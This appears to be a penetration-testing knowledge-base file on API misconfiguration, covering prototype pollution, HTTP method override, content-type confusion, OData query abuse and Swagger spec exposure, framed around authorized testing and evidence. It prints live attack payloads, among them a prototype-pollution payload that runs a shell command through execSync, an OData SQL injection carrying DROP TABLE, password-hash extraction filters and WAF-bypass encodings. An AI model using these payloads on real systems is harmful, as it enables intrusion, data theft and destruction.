# API Security Misconfiguration — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.
>
> Scope note: mass assignment field-abuse lives primarily in `mass-assignment.md`, JWT
> signature/crypto forging in `jwt.md`, CORS misconfiguration in `cors.md`. THIS file owns:
> prototype pollution, HTTP verb tampering, content-type confusion, OData query-layer abuse, and
> Swagger/OpenAPI spec-exposure chains. Cross-reference rather than duplicate.

## Attacker Model
Modern APIs are built from a stack of frameworks (Express/Node, ASP.NET, Spring, OData) each with
their own implicit coercion/merge/routing behavior. Misconfiguration here means the framework did
something "helpful" — merged untrusted JSON into an object prototype, honored a method-override
header, exposed its own schema — that the developer never consciously enabled.

## Testing Checklist — Prototype Pollution
1. Find an object-merge primitive: any endpoint that accepts a JSON object and merges/patches it
   onto existing server state — profile, address, preferences, settings, cart, admin job,
   import, webhook config are the highest-yield targets. Try both JSON and form encodings.
2. Pollute a harmless marker property first, confirm it lands, THEN look for a sink — don't stop
   at a 200 response to `__proto__`:
   ```json
   {"__proto__":{"polluted":"pp-1337"}}
   {"constructor":{"prototype":{"polluted":"pp-1337"}}}
   ```
   Form/query equivalents: `__proto__[polluted]=pp-1337`, `constructor[prototype][polluted]=pp-1337`.
3. Trigger a SEPARATE sink after pollution — request account/profile/admin/job/export/
   search/render endpoints and diff against baseline. Signals: changed JSON defaults, unexpected
   fields, server errors mentioning object properties, changed job output, template/render
   errors, command/job behavior changes.
4. Escalate only through a LEARNED sink — candidate properties depend on what the sink consumes:
   ```json
   {"__proto__":{"isAdmin":true,"role":"admin"}}
   {"__proto__":{"json spaces":10}}
   {"__proto__":{"status":555}}
   {"__proto__":{"shell":"/bin/bash","argv0":"node","NODE_OPTIONS":"--inspect"}}
   {"__proto__":{"execArgv":["--eval","process.mainModule.require('child_process').execSync('id')"]}}
   ```
5. For exfil/impact proof prefer a controlled marker over reading real secrets/env unless scope
   explicitly permits — RCE-shaped payloads above are a LAST step after the sink is proven, not
   the first probe.
6. Chain value: Node.js dependency gadget chains (lodash, mongoose, jQuery merge) that reach
   `child_process.spawn` turn prototype pollution into RCE — see `rce.md` for the gadget-chain
   angle once pollution is confirmed.

## Testing Checklist — HTTP Verb / Method Tampering
1. GET-bypass-CSRF: does the state-changing action also accept GET with the same params (CSRF
   protections are frequently POST-only)?
2. `X-HTTP-Method-Override` / `X-HTTP-Method` / `_method` body param: send a blocked/privileged
   method (DELETE/PUT) as a POST carrying the override header — many frameworks honor it even
   when the route's own method restriction would otherwise reject it.
3. `TRACE` enabled — check for Cross-Site Tracing exposure of auth headers.
4. Case/method confusion: some auth middlewares register routes by exact method string; try
   lowercase/mixed-case HTTP methods if the stack allows raw socket requests.

## Testing Checklist — Content-Type Confusion
1. Send the SAME payload as `application/json`, `application/x-www-form-urlencoded`, and
   `multipart/form-data` against the same endpoint — auth/validation middleware is often bound to
   one content-type parser and silently skipped for the others.
2. XML-as-JSON / JSON-as-XML: if the stack has an XML parser anywhere in the pipeline (SOAP
   legacy, OData `application/xml` bodies), check whether sending XML to a JSON-declared endpoint
   reaches an XXE-capable parser — see `xxe.md`; CVE-2019-17554 (Apache Olingo OData XXE) is the
   concrete precedent.

## OData `$filter`/`$select`/`$expand` Abuse (SharePoint, Dynamics 365/Power Platform, SAP
NetWeaver/Fiori, any ASP.NET `Microsoft.AspNetCore.OData` project)
OData exposes SQL-shaped query operators (`eq`, `ne`, `and`, `or`, `substringof`, `startswith`,
`tolower`, `concat`, `replace`) that look SQL-ish but aren't — so keyword-blacklist WAFs routinely
fail open on OData traffic.
1. **Boolean-logic blind extraction** via `startswith`/`substringof`, iterating a prefix
   character-by-character and using response cardinality / `@odata.count` as the oracle — no
   `'`/`--` ever sent, so SQLi signatures never fire:
   ```
   GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'a')
   ```
   Extracted Dynamics 365/Power Apps Portals password hashes/PII/financial data in the wild
   (Dec 2023, patched May 2024 — Stratus Security).
2. **`$orderby`/`$select` column-disclosure bypass** — column-level ACLs are enforced on the
   projection (`$select`) but NOT on `$orderby`/`$filter`; sort on a protected column you can't
   `$select` and the response ORDER leaks it:
   ```
   GET /api/data/v9.0/contacts?$orderby=emailaddress1 desc&$select=fullname
   ```
3. **`$batch` multipart/mixed smuggling** — WAFs that scan only the outer request body (or don't
   natively parse `multipart/mixed`) skip every inner batched sub-operation entirely. Send the
   real attack payload as one of several batched inner requests.
4. **Encoded/non-canonical operator bypass** of keyword-blacklist WAFs: URL-encode the `$`
   (`%24filter=`), double-encode it (`%2524filter=`), use path-segment style (`/Users(1)/$value`),
   or mixed-case operators (`Eq`, `tolower`) — the OData server normalizes all of these before
   evaluating the predicate; the WAF keyed on the literal string often does not.
5. **OData → real SQLi** when the library string-concatenates the filter into SQL instead of
   using an ORM: `$filter=Name eq 'x'); DROP TABLE Users--'` (OData/WebApi issue #2352). XML
   variant: CVE-2019-17554 (Apache Olingo XXE). DoS variant: CVE-2018-8269 (deep `$filter`
   recursion → stack overflow).
6. **`$expand` navigation-property IDOR** — ACL decorators applied to the top-level entity set
   are NOT re-checked when the engine joins along a navigation property:
   `GET /Orders?$expand=Customer($expand=PaymentMethods($expand=Card))`. Root cause of the 2021
   PowerApps Portals 38M-record mass leak.
   Detection: `OData-Version`/`DataServiceVersion` response headers, `/_api/`, `/odata/`,
   `/_vti_bin/`, `/api/data/v9.x/`, `/sap/opu/odata/` paths. `$metadata` anonymous access leaks
   the full schema.

## Swagger / OpenAPI Spec Exposure
Default spec routes (`/swagger`, `/swagger/v1/swagger.json`, `/swagger-ui.html`, `/v3/api-docs`,
`/openapi.json`, `/docs`, `/redoc`, `/q/openapi`) ship enabled in many frameworks and are left on
in production — the spec is a complete attack map (every endpoint, method, param types/formats/
max-lengths, model schemas, validation rules).
1. **Spec → mass IDOR/BOLA**: `jq '.paths|keys' swagger.json` then swap path IDs for a victim's
   via Autorize/`ffuf -mc 200`. Classic case: spec documents
   `/api/admin/users/{id}/reset-password` but the controller is missing its
   `[Authorize(Roles="Admin")]` attribute.
2. **Spec → mass-assignment payload construction**: `components.schemas.UserUpdateDto` lists
   every model field including privileged ones (`isAdmin`, `emailVerified`, `tenantId`, `role`);
   copy the schema verbatim into `PATCH /users/me` plus the privileged fields — works whenever
   DTOs aren't split into read-vs-write models (feeds `mass-assignment.md`).
3. **Hidden endpoints**: specs document `/internal/*`, `/debug/*`, `/v0/*`, `/legacy/*` that no
   UI references — reachable, usually missed by WAF rules and auth reviews.
4. **Swagger UI `configUrl` takeover**: Swagger UI loads its config from `?configUrl=`; if
   unsanitized, host an evil OpenAPI spec and send the victim a link to the LEGITIMATE Swagger
   UI with `?configUrl=https://evil/spec.json` — the spec's routes point back at the legitimate
   origin, so "Try It Out" fires same-origin AUTHENTICATED requests (H1 #3124103, US DoD, 2025).
5. Disclosed cases for calibration: CVE-2018-25031 (Swagger UI spec-injection, bundled in
   Swashbuckle/NSwag), Swagger UI DOM XSS 3.14.1→3.38.0 (outdated bundled DOMPurify — live on
   PayPal/Atlassian/Microsoft/GitLab/Yahoo per public writeups), H1 #2534300 (Ionity HTML
   injection in Swagger UI), H1 #1656650 (reflected XSS via `url=`), CloudSEK 2024 (6,000+
   exposed Swagger UI instances on Shodan abused to invoke verified-business WhatsApp
   send-message endpoints), CVE-2023-38337 (rswag directory traversal).
6. Also check the swagger-ui XSS angle directly: a fuzzed `swagger-ui/` path found via recon can
   itself be vulnerable — see https://github.com/seanmarpo/webjars-swagger-xss for the known
   webjars-bundled-version XSS chain (raw community tip, not yet a confirmed instance here).

## Known False-Positive Patterns
- Prototype pollution `200`s on the pollute step but NO downstream sink ever reflects the
  polluted property — not exploitable, informational at best.
- OData `$orderby`/`$filter` on a column that IS covered by row-level security (not just
  column-level `$select` ACL) — confirm the leak is actually the PROTECTED column's data, not a
  column that was never restricted.
- Swagger spec exposed but every documented endpoint independently enforces its own auth
  correctly when tested — spec exposure alone (without a resulting exploitable endpoint) is
  informational/low, not critical.

## Evidence Requirements
- Prototype pollution: pollute request + the SEPARATE sink request/response showing the
  polluted property took effect.
- OData: the `$filter`/`$orderby`/`$batch` request + response demonstrating the specific
  column/row disclosed, plus a baseline showing the same data is NOT reachable via the
  documented/intended query path.
- Swagger: the spec URL + the specific endpoint from the spec that was exploited, with its own
  before/after proof (the spec alone is not a finding).

## Related Writeups
No direct prototype-pollution/OData/Swagger writeup matched writeups/index.md by name at time of
writing — this is a newer (2023-2025) surface relative to the indexed corpus. Re-run
`update` pipeline periodically to pick up fresher writeups as they're ingested.

## Sources
- skills2/hunt-api-misconfig/SKILL.md (HackerOne public, OWASP API Top 10 2023, public research
  — includes 2024-2026 OData and NSwag/Swagger sections with named CVEs and disclosed reports)
- skills2/web2-vuln-classes/SKILL.md §12 (API Security Misconfiguration — cross-check only,
  condensed subset of the same material)
